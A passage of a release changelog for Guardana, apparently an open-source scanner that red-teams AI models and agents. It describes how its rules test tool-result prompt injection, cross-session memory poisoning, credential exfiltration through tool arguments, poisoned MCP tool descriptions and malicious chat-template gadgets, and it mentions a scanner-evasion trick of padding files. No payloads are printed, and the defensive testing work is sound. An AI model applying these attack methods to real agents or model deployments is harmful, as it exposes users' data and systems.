  1) is still comparable after upgrading: `diff` and `inspect` carry it forward as
  they read it. What version 1 never recorded arrives as an explicit unknown — no
  usage, no execution settings, and **no gate verdict**, because recomputing one
  would apply today's thresholds to another build's run.
- **Three gate outcomes instead of two** (`guardana.core.gate`): `pass`, `fail`,
  and `indeterminate` — the run could not answer. A stopped run outranks a
  finding, a finding outranks a check that could not run. `gate()` stays a boolean
  for embedders; the distinction is what lets a CI job tell a broken setup from a
  target that got worse.
- **SARIF now fills in its `invocation` object**: `startTimeUtc`, `endTimeUtc`,
  `exitCode` and `exitCodeDescription` alongside the `executionSuccessful` and
  `toolExecutionNotifications` it already carried.
- **`guardana.core.testing.manifest_for`** — a run manifest for tests, so a test
  about rendering is not also a test about clocks and run ids.
- **Generated documentation truth** (`scripts/generate_docs.py` →
  `docs/generated/`): rule summary, full catalog, evaluator catalog and taxonomy
  coverage, all read from the installed registry. Prose links to them instead of
  repeating counts that drift. `release.py` regenerates them; a test fails if they
  are stale.
- **`test_docs_consistency.py`** — one canonical version. It fails when the README
  calls the wrong version current, when a version appears twice in the roadmap
  table, when `ROADMAP.md` describes a version other than the released one, when
  the changelog has no entry for it, or when a documented Action pin drifts from
  the released minor. Every one of those had actually happened.
- **`docs/product-status.md`** — maturity per component and the limitations worth
  knowing before adoption: the agent harness is ours rather than yours, `monitor`
  is scheduled, RAG coverage is a slice, text only, "OpenAI-compatible" is not a
  guarantee, plugins are code you install.
- **`docs/threat-model.md`** — assets, ten threats with an honest stance on each,
  and what is not mitigated today (plugin trust is the sharpest edge).
- **`docs/safe-testing.md`** — what an active run really does, what Guardana never
  does, and the gap that remains: Guardana simulates the tool, your deployment
  might not.
- **Design documents** for the v0.7 work, written before the code:
  `docs/design/run-manifest-v2.md`, `collector-domain-model.md`,
  `privacy-and-redaction.md`, `exit-codes.md`.
- **Eight further project principles** in `CLAUDE.md` (company usability before
  coverage volume; no public claim without generated or cited evidence; no false
  green from any direction; versioned migratable schemas; tenancy considered on
  every server change; declared impact and cost per active rule; no API freeze
  before the domain model is complete; documentation as acceptance criteria), plus
  contribution lanes and a PR checklist in `CONTRIBUTING.md`.

### Fixed

- **The landing page advertised 25 rules while 32 shipped.** The count, the
  build/runtime split and the terminal demo's output had all been hand-maintained
  since 0.3, one element below a version marker the release tooling rewrote on
  every release — automation covering the version and nothing else is what makes
  stale prose look maintained. The page is reconciled with the registry, its
  runtime list now shows the agentic checks 0.5 shipped, and
  `test_landing_page.py` pins all three counts so the drift cannot recur.
  `CLAUDE.md` and `CONTRIBUTING.md` state the five places a user-visible change
  has to touch, and say to prefer a test over a promise.

### Changed

- **`scripts/sync_site.py` rewrites the landing page's rule counts from the
  registry**, and `release.py` runs it in the same pass as the version bump — so
  a release cannot ship a page claiming last quarter's numbers. `--check` reports
  staleness without writing. Both it and `test_landing_page.py` fail loudly if a
  claim disappears from the page rather than skipping it quietly, because a claim
  nothing checks is how this drifted for three releases.
- **`Homepage` on all five packages now points at `https://guardana.dev`**, the
  landing page, instead of the organisation domain. Contact addresses stay on
  `@guardana.io`.

## [0.6.0] - 2026-07-31

### Added

- **`guardana diff` — the re-test gate.** `scan`, `probe` and `monitor` all answer
  *how is it now*. Nothing answered the question a team has at every change — a
  new model, an edited system prompt, one more tool: **is it worse than it was?**
  `guardana diff before.json after.json` compares two saved runs and fails the
  build on deterioration. Exit `1` on a regression, exit `2` when the two runs
  cannot honestly be compared, and never a quiet `0` for either.

  It is not list subtraction, and four things had to be right before it could be
  written at all:

  - **A check has to be recognisable across runs whose evidence differs by
    design.** The waiver fingerprint is rule + file + description, and for a
    dynamic finding the description is the evaluator's rationale — which three
    built-in evaluators fill with a verbatim quote from the model. Comparing on it
    would report movement on every re-run of an unchanged system. The comparison
    key is that fingerprint minus the description, with the location taken
    relative to what the run examined: against a live model it collapses to empty,
    which is what lets a swap from `…#llama3` to `…#llama4` compare at all instead
    of reading as every check vanishing and every check appearing.
  - **"Worse" has five meanings**, and the one people forget is *we can no longer
    tell*: a check that used to reach a verdict and now cannot lowers the finding
    count, so a comparison that counted would call going blind an improvement.
  - **A waiver is not a fix.** Adding a finding to a baseline reports as a changed
    waiver, never as a resolved problem.
  - **A narrower run is not a better one.** A run made with a tighter profile
    reports its missing rules as lost coverage — a regression — rather than as
    findings that went away.

  Each side of the comparison carries its own `RunContext` (what that run examined,
  and the digests of the rules it ran). Per-side on purpose: normalising both runs
  against one root is exactly what breaks the model-swap case, and a shared
  parameter makes that mistake writable.

  Noise is handled by comparing a check's *state* rather than a tally: a model
  either fails a check or it does not, which is far steadier than how many prompts
  it failed. A changed count is reported and never gates on its own. Confidence
  thresholds apply to regressions backed by a graded verdict — and deliberately
  not to a check going blind or a rule that stopped running, because an ungraded
  result carries confidence 0.0 by definition and a policy that filtered
  everything by confidence would let a stricter setting switch those two off.

- **A run can be saved and read back.** `--output <path>` on `scan` and `probe`
  writes the report to a file (a shell redirect looked like enough until the file
  became an input — PowerShell writes UTF-16). With `--format json` that file now
  carries a `schema_version` and a `run` block: tool version, target, profile,
  when, and **which** rules ran with a digest of each. `guardana.core.report.load_report`
  reads it back — the first deserializer in the project — and refuses anything it
  cannot read exactly, because a run silently read as empty produces a comparison
  reporting that nothing got worse.

- **`Rule.digest()`**, a contract on the base class: a short hash of what a rule
  *is*, so a comparison can tell a worse model from a sharpened test. YAML rules
  hash their own parsed declaration, which is also what keeps the probe's per-run
  canary out of it. A third-party rule is comparable without its author doing
  anything.

### Changed

- **`ScanResult.rules_run` names the rules that ran instead of counting them**
  (`rules_run_count` is derived, so the two cannot drift apart). A count cannot
  tell "this rule found nothing" from "this rule never ran", which means two runs
  made with different profiles compared as an improvement — the same fail-open the
  `observations` channel exists to prevent, one question further out. **Breaking
  for anyone constructing a `ScanResult` directly.**
- **The collector envelope is now v4**, adding `summary.rules_executed`. A
  collector that only saw a count showed an agent with a narrowed profile as
  green. The collector accepts v2, v3 and v4.
- **`monitor` no longer has its own idea of "worse".** It compared three counts
  and could not see a finding that got more severe, a check that stopped being
  gradable while the count stayed flat, or one rule dropping out of a plan of the
  same size. It now calls the same comparison `guardana diff` runs, so there is one
  definition of regression in the project rather than two that drift apart.

### Fixed

- **The prose beside the moving Action pin stayed on 0.3 through 0.5.0.** The pin
  itself was rewritten to `@v0.5`, and the sentence next to it in `README.md` and
  `docs/integrations.md` went on telling readers the tag points at "the latest
  0.3.x" — the automation moved the tag and left its explanation, one line over.
  Both are now rewritten in the same pass as every other version marker, and the
  release-tooling test pins them to the released version, so the next release
  cannot repeat it a third time.

## [0.5.0] - 2026-07-29

### Added

- **Guardana grades an agent run, not just a reply.** `offer_tools` answered one
  question — which tool did the model reach for first — and the interesting
  agentic failures are not there. A confused deputy needs a tool *result* to
  carry the injection; over-broad arguments need a task that justified a narrow
  one; nothing about either shows up in the reply text. `guardana.core.trajectory`
  drives the loop: Guardana plays the harness, offers tools, hands back what a
  `ToolDouble` says, and never executes anything. `Trajectory` hangs off
  `Exchange` rather than replacing it, so `Evaluator.evaluate` keeps its shape and
  all five existing evaluators grade a run unchanged.
- **Memory and context poisoning (ASI06, `AML.T0080`/`AML.T0080.000`).** What
  separates an agent from a chat is that a note written in one conversation comes
  back in the next and the model treats it as its own prior context. A YAML rule
  can now declare `memory: read`/`memory: write` tools and a `then:` task that
  runs in a **fresh session** against the same store: Guardana writes in the
  first, grades the second, and only the store crosses the boundary — otherwise
  the check would be proving a single-turn injection the model can still see. The
  store is built per run, never at parse time, so one target's notes cannot reach
  the next target's probe. If the agent never read its memory back, the verdict is
  `inconclusive`.
- **Four agent rules**, all graded on facts about the run rather than on an
  opinion about it: `agent.tool_result_injection` (confused deputy, ASI01/ASI02,
  `AML.T0053`/`AML.T0086`), `agent.credential_exfiltration` (a planted marker
  leaving through a tool argument, ASI03/`AML.T0098`) and
  `agent.tool_argument_scope` (a glob where the task named one file, ASI02/
  `AML.T0101`) and `agent.memory_poisoning` (ASI06). **31 built-in rules.**

  Rules that drive two sessions cost twice their `max_steps`, which the probe
  cost gate caught the moment the first one landed. `TrajectoryRule.budget` states
  the real number, because a cost that is only true per session is not one anyone
  can plan a probe around.
- **A live MCP server is a target** (`guardana probe --mcp <url>`, ASI04). A tool
  description is fed to the agent's model as trusted context, so an instruction
  hidden in one is indirect prompt injection with an audience of one — and reading
  it from the *running* server is what catches a description changed after it was
  approved, which a file scan cannot see. Approve a manifest with
  `--write-mcp-pin`, compare with `--mcp-pin`, and a divergence is a **rug pull**
  (`AML.T0109`). Without a pin, drift is reported `inconclusive`, never as a clean
  server: "nothing changed" and "we have no idea whether anything changed" are
  different answers. The client is JSON-RPC on the standard library — **no new
  dependency**. Streamable HTTP talks to something already running; an stdio
  server is *started* by Guardana, which is the only place the engine executes the
  thing it examines, so it takes an explicit `--allow-exec`. **32 built-in rules.**
- **A `tool_call` evaluator** with four criteria — `forbidden_tools`,
  `canary_in_arguments`, `forbidden_argument_values` and `delivered_by`. The last
  is what keeps the check honest: it names the tool whose result carries the
  payload, and if the model never called it the injection never arrived, so the
  verdict is `inconclusive` rather than a model that looks robust for having
  ignored the document. A rule that configures no criterion at all grades
  `inconclusive` too.
- **Bounds on a run, and each one ends it as `inconclusive`.** Steps (6 by
  default, 12 ceiling), tool calls answered per step (8), tool-result and history
  bytes (1 MiB / 8 MiB), and a 120 s deadline. The history is **never trimmed to
  fit** — the span that would be dropped is exactly the one carrying the payload,
  so trimming deletes the evidence and then reports clean. A verdict that can no
  longer change stops the run, which is correctness and cost in one move.
  `test_probe_cost.py` pins all of it by counting model calls, the way
  `test_scan_cost.py` counts parses.
- **`ChatMessage` learned the `tool` role** (plus `tool_calls` and
  `tool_call_id`, and `ToolCall.id`, which the wire format returns and the parser
  used to drop). `Exchange.transcript` now renders tool calls and results
  explicitly: they live in fields rather than in `content`, so a content-only
  transcript showed a tool-calling turn as an empty line and hid the half that
  matters — from the judge and from the human reading the evidence alike.
- **`guardana calibrate`** — the plumbing that turns the calibration measurement
  into a routine. It grades a JSONL corpus of labelled samples and reports
  accuracy, Brier and ECE; a **starter corpus ships with Guardana**, generated
  from the project's own scripted doubles, and stays open source because a starter
  corpus is a security capability. A corpus line it cannot use is an error, never
  a skipped sample: a corpus quietly one row shorter measures something other than
  what its author meant and the number still looks like a calibration. An
  unreliable measurement exits non-zero, because "we measured nothing" must not
  read as "we measured, and it was fine".
- **`llm_judge` reports a calibrated confidence**, capped by the accuracy it was
  measured at — agreement between samples of one judge measures consistency, not
  correctness, and a judge can agree with itself every time and still be wrong.
  With no measurement recorded it reports raw agreement *and says so in the
  rationale*. A calibration is bound to the versioned rubric it was made for, so a
  changed rubric cannot inherit an older number.
- **A judge-graded ASI01 goal-hijack rule, shipped opted-out** in
  `catalog/optional/`. Whether an agent abandoned its goal is semantic and no
  deterministic grader settles it — but no built-in rule uses `llm_judge`, and an
  unconfigured evaluator is an error under the default policy, so enabling it by
  default would turn every judge-less `probe` red.
- **The OWASP Top 10 for Agentic Applications (ASI01–ASI10) and the agentic MITRE
  ATLAS techniques.** `guardana.core.taxonomy` is now a package, and rules carry
  the references they had already earned: `AML.T0080` (AI Agent Context
  Poisoning) and its `Memory` sub-technique, `AML.T0110` (AI Agent Tool
  Poisoning), `AML.T0053` (Tool Invocation), `AML.T0086` (Exfiltration via Tool
  Invocation), `AML.T0109` (Supply Chain Rug Pull), `AML.T0011.002`/`AML.T0104`
  (poisoned agent tool, used and published). The ASI edition label is **2026**
  though publication was December 2025 — the same convention `OWASP-LLM-2025`
  follows, that edition having shipped in 2024.
- **A fourth entry-point group, `guardana.taxonomies`.** Mapping every rule to a
  public framework is mandatory here, so the framework list could not stay
  closed: a company mapping to its own control catalogue registers `TaxonomyRef`s
  and writes `taxonomy: [ACME-14]` in YAML beside `LLM01`. Registration happens
  through an installed package rather than a string in a rule file, so an unknown
  id in `taxonomy:` is still a load error. Redefining a known short id is refused
  — overriding a *rule* changes what you check, overriding `LLM01` changes what a
  report claims to an auditor, for the built-in rules too.
- **Evaluators declare the `expect:` fields they read** (`Evaluator.expects`), and
  `Expectation` carries evaluator-specific fields alongside the two the engine
  handles itself. `expect:` accepted exactly `canary` and `goal` before, so a
  third-party evaluator could never be configured from YAML at all — strictness
  with no seam. The strictness is unchanged: a field the named evaluator does not
  read is an error, at load for the evaluators core ships and in the `errors`
  channel for a plugin's, which is the first moment the plugin exists.

### Changed

- **`CalibrationReport.brier`, `.expected_calibration_error` and `.accuracy` are
  now `float | None`.** They returned `0.0` when nothing was graded — a flawless
  score for a measurement that never happened, with `is_reliable` the only thing
  between a reader and it. Anyone reaching for `report.brier` without checking
  first saw perfect calibration where there had been none. The roadmap named two
  of the three; `accuracy` lied in exactly the same way. A public API change, made
  now because 0.5 is still before the compatibility promise 1.0 makes.

### Fixed

- **A dynamic YAML rule must now declare `requires: [chat]`.** Every built-in
  already did, but nothing enforced it — harmless while one endpoint-kind target
  existed, and a trap the moment a second one did: a rule without it would be
  planned against an MCP server, find no chat interface, return nothing, and be
  counted as a rule that ran and found nothing wrong. For the same reason the five
  `if not isinstance(target, EndpointTarget): return` guards now raise instead of
  returning quietly; capabilities already guarantee compatibility, so reaching one
  means the contract broke, and that belongs in `errors`.
- **Security: a rule shape the engine did not recognise never got its canary
  planted.** The probe resolved a rule's canary through
  `isinstance(rule, YamlRule | ScenarioRule)`; anything else was routed to the
  pass where nothing is planted, so `CanaryEvaluator` looked for a marker that
  was never there and reported a confident `pass` — a fully leaking model graded
  clean. That had already shipped once for `ScenarioRule`, and it applied to
  *every* third-party rule class until now. Planting is a contract on `Rule`
  (`with_canary`), and a rule that grades by canary while refusing to take one is
  rejected at registration.
- **The `[0.4.0]` changelog heading was deleted by the release-notes fix that
  followed it**, leaving the whole 0.4.0 section under `[Unreleased]` — where the
  next release would have rolled it into 0.5.0 and left 0.4.0 with no notes.
- **Three documented versions sat on 0.3 through the 0.4.0 release.** The landing
  page header, the security policy's supported-versions line, and the README's
  roadmap table all still said 0.3 — the same staleness the Action-pin automation
  was added to prevent, one file over, because only the pins were automated.
  `scripts/bump_version.py` now rewrites these markers in the same pass and
  refuses the bump if any of them has been reworded away, and a test pins all
  three to the released version. The delivered v0.4 section is out of
  `ROADMAP.md`, where shipped work does not belong.

## [0.4.0] - 2026-07-27

### Fixed

- **Security: a Python file too large to read vanished from the scan.** The new
  shared read returned "no tree" for an oversized file exactly as it does for one
  that is not valid Python, so padding a malicious loader past the 16 MiB limit
  removed it from every static rule and nothing in the report said so. Reading is
  now three outcomes, not two: a file the scan was *prevented* from examining
  (too large, unopenable, not a regular file) is recorded and surfaces in
  `errors`, which fails the gate; a file that simply is not runnable Python stays
  quiet, because a rule looking for Python constructs genuinely has nothing to
  find there.
- **Security: an unreadable component was inventoried as though it had been
  examined.** The size probe used `stat()`, which succeeds on a file whose
  contents cannot be opened, so a `model.onnx` with no read permission appeared
  with a size while every rule had skipped it. It is now opened, and a component
  that cannot be is marked `read: failed`. The test that was meant to pin this
  asserted `read == "failed" or "size_bytes" in attributes` — a second disjunct
  that is always true, so it passed either way. Fixed too.
- **Ctrl-C and an unreachable endpoint end a concurrent probe again.**
  `ThreadPoolExecutor` workers are non-daemon and CPython joins them at
  interpreter exit, so a probe printed `could not reach endpoint`, returned, and
  then sat there while every in-flight rule finished — up to the socket timeout
  times the retry count, per request. The pool is now hand-rolled from daemon
  threads, and once the endpoint is known to be down no further rule is started
  against it.
- **`Retry-After: nan` no longer wrecks a probe.** `float("nan")` parses without
  raising and survives both `max` and `min` (every NaN comparison is false), and
  `time.sleep(nan)` raises — so a rate limit was reported as "check could not
  run" for every rule that touched the endpoint. Non-finite values now fall back
  to the exponential backoff.
- **`observations` paths are relativized with the findings.** A report mixed
  repo-relative finding paths with absolute component paths, so the run-to-run
  diff the channel exists for called every component changed as soon as the
  checkout moved, and an uploaded report carried the checkout path that the
  findings beside it were deliberately scrubbed of.
- **`PythonSource.nodes()` really is in document order.** The index was built
  from `ast.walk`, which is breadth-first, so a module-level call came back
  before an earlier one nested in a function — while the docstring and
  `docs/writing-rules.md` promised source order to rule authors. Nodes are now
  sorted by position.
- **A failed source read is cached even once the cache budget is spent**, so the
  "every rule sees the same answer" guarantee no longer depends on how much
  Python the target contains.
- **`bump_version.py` validates before it writes.** A docs file that had lost its
  Action pin aborted the run *after* the five pyprojects and `__version__` were
  already rewritten, leaving a half-bumped tree with a stale `uv.lock`.

### Added

- **`probe` and `monitor` run rules concurrently** (`--concurrency`, default 4).
  Dynamic rules spend nearly all their time waiting on a model, so overlapping
  them is the biggest wall-clock win available. Results are collected in rule
  order whatever finishes first, so two runs of the same probe produce the same
  report and a CI diff stays signal. Artifact scanning stays sequential on
  purpose: it is local, already linear-cost, and a pool there would cost
  determinism for little gain. `Runner` defaults to sequential so embedding
  Guardana never silently opens N connections to someone's model. Measured
  against a stubbed endpoint with the 8 shipped runtime rules: **1.91 s → 0.69 s
  at the default 4** (2.8×), and 0.36 s at 8 — the ratio holds at real model
  latency, since the run is almost entirely waiting.
- **Rate limits are retried instead of ending the probe.** `429` and the
  transient `5xx` statuses get capped exponential backoff that honours
  `Retry-After` — bounded to 30 s, so a server answering `Retry-After: 86400`
  cannot park a scan for a day. Retries are bounded and a failure that survives
  them is raised, never turned into a silent "no reply". A sustained 429 now
  names `--concurrency` rather than repeating the generic 4xx advice to check an
  auth header that is working fine.
- **`ScanResult.observations` — what the scan saw, beside what it found.**
  `guardana.core.observation` and `guardana.core.inventory` record the components
  a run encountered: models with their format and size, dependency manifests,
  datasets, notebooks. Rules produce findings, which is a record of *problems* and
  the wrong shape for "what is deployed here" or "what changed since last run".
  The inventory is taken from the target, not from the rules — otherwise
  excluding a rule would quietly shrink the component list — and a component that
  could not be read is listed as unread rather than dropped. It carries no
  regulatory vocabulary at all: mapping these facts onto CycloneDX or an audit
  template belongs to an extension package, so no external calendar ages the
  engine. Surfaced in the JSON renderer and counted in the human summary.

- **`guardana.core.source` — read a Python file once, not once per rule.**
  `read_python_source()` returns a `PythonSource`: the text, the parsed tree, and
  the tree's nodes grouped by type, built with a single walk. It returns data and
  never a verdict, the same split `guardana.core.formats` draws for model files.
  `ArtifactTarget.python_source()` caches it for the life of one scan, under a
  memory budget — trees measure ~9.3× the size of their source, so past the
  budget the cache stops growing instead of growing unbounded. A file that cannot
  be read or parsed caches as `None` too, deliberately: a retried failure would
  let two rules disagree about the same scan and make the report depend on rule
  ordering. `ArtifactTarget` also lists the tree once and filters per call
  instead of walking it for every rule.

  Measured on this repository (452 files, 19 build-time rules): tree walks 26 →
  2, file opens 2025 → 462, `ast.parse` 1477 → 213, engine run 1090 ms → 175 ms,
  and `guardana scan packages` end to end 1.27 s → 0.36 s. The deliberately
  vulnerable demo fixture still reports the same 12 findings — faster, not
  shallower.

  This is a security property, not a comfort: a scan nobody waits for is one that
  gets switched off, and a switched-off scanner fails open at a level no rule can
  defend. A **cost gate** (`test_scan_cost.py`) now pins it by counting
  operations rather than seconds, so it behaves the same on a loaded CI runner as
  on a laptop — and it is verified to fail when the sharing is removed (42 parses
  instead of 6 on the same fixture).

### Fixed

- **The documented GitHub Action pin pointed two releases back.** The README, the
  integrations guide and the landing page all told users to pin
  `guardana/guardana@v0.1` while 0.3.0 was current. That is worse than a broken
  link — the workflow still runs, just without the fail-closed fixes 0.2 and 0.3
  shipped. The pins now name the current series, and `scripts/bump_version.py`
  rewrites them in lockstep with the package versions, failing loudly if a
  documented file stops carrying one and deliberately leaving a pre-release alone
  (`release.py` does not move the stable tag for one either). A test pins the
  documented pins to the released version, so the two cannot drift again.

- **The agent auto-format hook was never actually shipped.** `CLAUDE.md` and the
  hook's own docstring both said it was checked in so every agent gets it, while
  `.gitignore` excluded all of `.claude/`. The hook now lives in
  `scripts/ruff_on_edit.py` — inside the tree `mypy --strict .` walks, since it
  skips dot-directories — and `.claude/settings.json` is tracked alongside it.
  Only machine-local state (`settings.local.json`) stays ignored.

### Changed

- **`probe` and `monitor` now default to 4 concurrent requests, not 1.** An
  existing cron against a metered endpoint quadruples its request rate on upgrade
  with no config change; pass `--concurrency 1` to keep the old behaviour. The
  library default stays sequential (`DEFAULT_ENDPOINT_CONCURRENCY = 1`), so
  embedding the engine never opens connections you did not ask for.
- **Seven product principles are now project law** (`CLAUDE.md`,
  restated for humans in `CONTRIBUTING.md`): no regulation or vendor name as
  logic in the engine, cost that grows with the target rather than the rule
  count, offline with no account, a fixed commercial boundary (engine and
  built-in rules stay open source — only hosting and curated content may ever be
  paid), a public-framework mapping on every rule, a justified dependency
  surface, and no real data in fixtures. A change that breaks one is wrong
  regardless of how it tests.
- **The roadmap is rewritten around the engine instead of around a regulation.**
  0.4 makes scan cost linear (one tree walk instead of 26, one file read instead
  of 4.8, one AST parse instead of 7, bounded concurrency in `probe`, and a
  benchmark that gates regressions); 0.5 makes agents a first-class target
  (OWASP ASI01–ASI10, the new MITRE ATLAS agentic techniques, trajectory
  grading, memory poisoning, live MCP supply chain); 0.6 adds run-to-run
  regression (`guardana diff`) and multilingual corpora; 1.0 freezes the
  extension API. The compliance evidence pack (CycloneDX ML-BOM) moves out of the
  engine into a separate extension package — the EU AI Act's high-risk duties
  were deferred to December 2027, and an engine that encodes a legal calendar
  ages with it.

## [0.3.0] - 2026-07-26

### Fixed

- **Security: the `errors` channel was dropped on three of the four paths that
  carry a result.** `ScanResult` gained a defaulted sixth field, and every place
  that rebuilt the dataclass field by field silently lost it — so `guardana probe`,
  `guardana monitor` and any `scan --baseline` run still printed `✓ No findings.`
  and exited 0 when a CRITICAL check had crashed. Fixed at the root: `ScanResult`
  now owns a `merged()` constructor, `apply_baseline` uses `dataclasses.replace`,
  and `_sub_registry` carries the source registry's load failures. A future
  channel cannot go missing the same way.
- **Security: `--write-baseline` never reported or gated checks that could not
  run**, so a team could commit a baseline missing whatever a crashed rule would
  have found. It now names each one and exits non-zero on them — while still never
  gating on the findings it is snapshotting, which is the point of the flag.
- **Security: a run-time `RuleLoadError` was a silent skip** while the identical
  error at load time failed the gate. Both are now recorded: the check did not
  run, and where it failed does not change that.
- **Security: the collector's read paths ignored `errors`.** `/stats` never
  aggregated them and the dashboard neither tiled nor listed them, so an agent
  whose checks were all crashing rendered as a clean one — the failure the v3
  envelope was added to prevent, one layer further out.
- **Security: the monitor had no `errors` alert condition**, so with
  `fail_on_error: false` a monitored model whose rules had started raising ran
  silently for days. It is baselined like `unverified`, of which it is the
  strictly worse sibling.
- **Security: calibration inverted every verdict at or below half confidence.**
  The prediction was re-derived from the probability instead of carrying the
  evaluator's stated outcome, so `LengthEvaluator` — which passes at exactly 0.5
  — measured as 0% accurate while grading every sample correctly. The module that
  exists to audit judges was publishing inverted numbers about them. The
  abstention caveat also now fires at half the corpus, as its docstring promised,
  instead of only above 50% of the *graded* subset.
- **A rule-local `OSError` no longer reports a healthy endpoint as down.** The
  re-raise is narrowed to connection failures (`URLError`/`EndpointError`); a rule
  that merely opens a missing local file is recorded instead of abandoning the run.
- **A provider returning the wrong type can no longer poison discovery.**
  `_absorb` validates before registering, so a provider returning a mapping (which
  iterates to strings) can no longer make the *next*, healthy entry point fail —
  isolation no longer depends on entry-point ordering.
- **`guardana rules` reports packs that failed to import**, and the human renderer
  no longer prints the `✓` all-clear next to a `! [ERROR]` line.
- **A rejected envelope is no longer swallowed as an outage.** A v3 agent posting
  to a not-yet-upgraded v2 collector gets a distinct message naming the schema
  mismatch, instead of one indistinguishable from an unreachable host.

### Added

- **`guardana.core.calibration` — the confidence, measured.** The project's
  central claim is that other scanners misjudge whether an attack succeeded and
  Guardana reports an honest confidence instead. That confidence was agreement
  across samples: a reasonable proxy, but an assertion, which is the same thing
  everyone else offers. `calibrate(evaluator, samples)` now measures it against
  known-correct labels and reports **Brier** and **expected calibration error**.
  ECE is the one that bites: an evaluator can be no better than a coin flip while
  claiming certainty every time, and accuracy alone will not show it.
  Building the labelled corpus needs no human: the deterministic graders already
  produce ground truth — a planted canary appearing verbatim is a fact, and so is
  the list of tools a model actually called. The report refuses to flatter, too —
  `inconclusive` verdicts are counted and excluded rather than scored as
  predictions nobody made, a corpus under `MIN_RELIABLE_SAMPLES` is returned as
  unreliable *with the reason*, and an empty corpus raises instead of returning a
  zero that reads like a perfect score. A report is keyed to the versioned
  evaluator id, so a changed rubric cannot inherit an old measurement.

### Fixed

- **Security: the engine could report a green build on a check that never ran.**
  A rule that raised landed in `rules_skipped` — the same bucket as "this target
  cannot satisfy that rule's capabilities", a normal and expected outcome — and
  `gate()` only failed when *zero* rules ran. So a CRITICAL rule crashing on a
  crafted artifact left 26 others running, `rules_run > 0`, and the build green.
  Reproduced against 0.2.0 before the fix. Checks that could not run now have
  their own `errors` channel and **fail the gate by default**.
- **Security: one broken plugin took the whole tool down.** `Registry.discover()`
  called `ep.load()()` with no isolation, so a single third-party entry point that
  failed to import — a pack pinned to a library you do not have, a typo in a
  provider — raised out of discovery and left the user with *no rules at all*,
  built-ins included. That got sharper the moment 0.2.0 published
  `guardana.core.formats` and started inviting third-party packs. Each entry point
  is now isolated; a broken one is recorded and the rest still load.
- **Security: a third-party rule with an ordinary bug aborted the scan.** The
  runner caught only `RuleError`, so a plugin raising `ValueError` (or anything
  else) ended the run. Every `Exception` is caught per rule now — and
  `BaseException` deliberately is not, so Ctrl-C and `SystemExit` still stop the
  scan. Findings a rule already yielded before dying are kept.
- **Security: a custom rule that would not load was only a stderr warning.**
  `CLAUDE.md` requires a YAML typo to raise at load time, because a gate you think
  you configured but do not have is worse than no gate — but `load_yaml_rule_dirs`
  downgraded exactly that to a warning and carried on green. It now feeds the same
  `errors` channel.

### Added

- **The `errors` channel, everywhere.** "No findings" had three meanings and only
  two were distinguishable. A *finding* is "a check ran and found something",
  *unverified* is "a check ran and could not tell", and an **error** is "a check
  never ran". The third is now first-class in `ScanResult`, in all four renderers
  (human, JSON, JUnit `<error>` rather than `<failure>`, SARIF
  `toolExecutionNotifications` with `executionSuccessful: false`), and in the
  collector envelope.
- **`fail_on_error` in `guardana.yaml`** (default **`true`**). The opposite
  default to `fail_on_inconclusive`, on purpose: `inconclusive` is a verdict — the
  check ran and honestly could not tell — while an error means it never happened.
  Set `false` if you would rather ship than fix the broken check.

### Changed

- **`rules_skipped` means one thing again:** the target cannot satisfy the rule's
  capabilities. A rule that raised no longer hides there. A rule whose *evaluator
  was never configured* is still a skip, not an error — that is a configuration
  state, not a defect.
- **Collector envelope `schema_version` 2 → 3**, carrying `errors` and its count.
  The collector accepts **both** 2 and 3, so a fleet can upgrade one agent at a
  time; a v2 agent simply reports no errors, which is honest, because a v2 agent
  could not observe them.
- **An unreachable endpoint still exits 2, not 1.** Connection failures against an
  endpoint target propagate rather than being swallowed into `errors`: every rule
  would fail identically, so it is a fact about the run, reported once at the top
  with its own exit code. The same exception from an artifact rule *is* rule-local
  and is recorded.

## [0.2.0] - 2026-07-26

### Added

- **Public model-format readers — `guardana.core.formats`.** Bounded, offline,
  deterministic, fail-closed readers for GGUF metadata and safetensors headers.
  They return data and no verdicts, so a third-party pack can ship threat
  knowledge without first writing a binary parser. Sizes claimed *inside* a file
  are checked against an explicit `Limits` before anything is allocated, so a
  crafted artifact costs a `FormatError`, not the scan. `guardana.core.testing`
  gains `build_gguf` / `build_safetensors`, so a crafted fixture is a dict
  literal in a test rather than a malicious binary in the repo.
- **New rule `guardana.supply_chain.chat_template` (CRITICAL/HIGH).** A model's
  chat template is Jinja source that ships inside the artifact and renders the
  moment the model is used — a gadget in it executes code with no inference and
  no `trust_remote_code` (CVE-2024-34359 in llama-cpp-python; CVE-2026-5760 in
  SGLang's rerank path, 2026). The rule reads the template as a *parsed value*
  from every carrier it can hide in: GGUF `tokenizer.chat_template`,
  `tokenizer_config.json` (both the string and the named-list form),
  `chat_template.json`, and the standalone `chat_template.jinja` that
  transformers has written by default since 4.47. It flags dunder chains, the
  `|attr` sandbox escape (CVE-2025-27516 — the escape from the very sandbox
  `transformers` renders templates in), `lipsum`/`cycler` gadget entry points,
  shell/`os` sinks, and template inclusion (HIGH). A template it cannot read is
  reported as *not scanned*, never as clean.

- **`remote_code_config` covers kernel-dispatch config injection (CVE-2026-4372).**
  A `config.json` whose private `_attn_implementation_internal` field names a Hub
  repository gets that repository downloaded and imported on load — and the kernel
  path never consults `trust_remote_code`, so `trust_remote_code=False` does not
  stop it. That is CRITICAL, and it is matched by key name rather than by value
  shape, because `_name_or_path` carries an identical-looking `owner/repo` string
  in most real configs. A kernel requested through the documented
  `attn_implementation` field is reported the way `trust_remote_code=True` is: a
  lead. Affects transformers 4.56.0–5.2.x with `kernels` installed; fixed in 5.3.0.

- **`hidden_instructions` reads safetensors `__metadata__`.** safetensors is the
  format people choose precisely because it cannot carry code, which makes its one
  free-text channel the natural hiding place for a directive in an artifact
  reviewers treat as inert — and hubs render it while agents read it back. Same
  contract as the rest of the rule: concealment is the signal, not prose.

- **New rule `guardana.supply_chain.onnx_graph` (HIGH/MEDIUM).** ONNX carries no
  pickle, which is why scanners skip it — ModelScan covers H5, pickle and
  SavedModel only. Three of its structural features are worth reading, and the
  rule reads all three: an operator **domain outside the standard set** (the
  runtime has to register a native operator library, i.e. machine code, before
  the model will run), an **`external_data` location** that climbs out of the
  model directory or is absolute (an arbitrary file-read primitive — firm HIGH),
  and **`metadata_props`** carrying invisible smuggling characters or an
  executable-looking payload. The graph is walked straight off disk with a
  dependency-free streaming protobuf reader that seeks past tensor payloads, so a
  multi-gigabyte model costs kilobytes of reading. A graph it cannot walk — or
  could not finish walking — is reported as *not scanned*.
  `guardana.core.testing.build_onnx` builds the fixtures.

- **`malicious_dependency` is advisory-backed.** A bundled, offline, **AI/ML-only**
  dataset replaces the one-package blocklist. It is deliberately not a general CVE
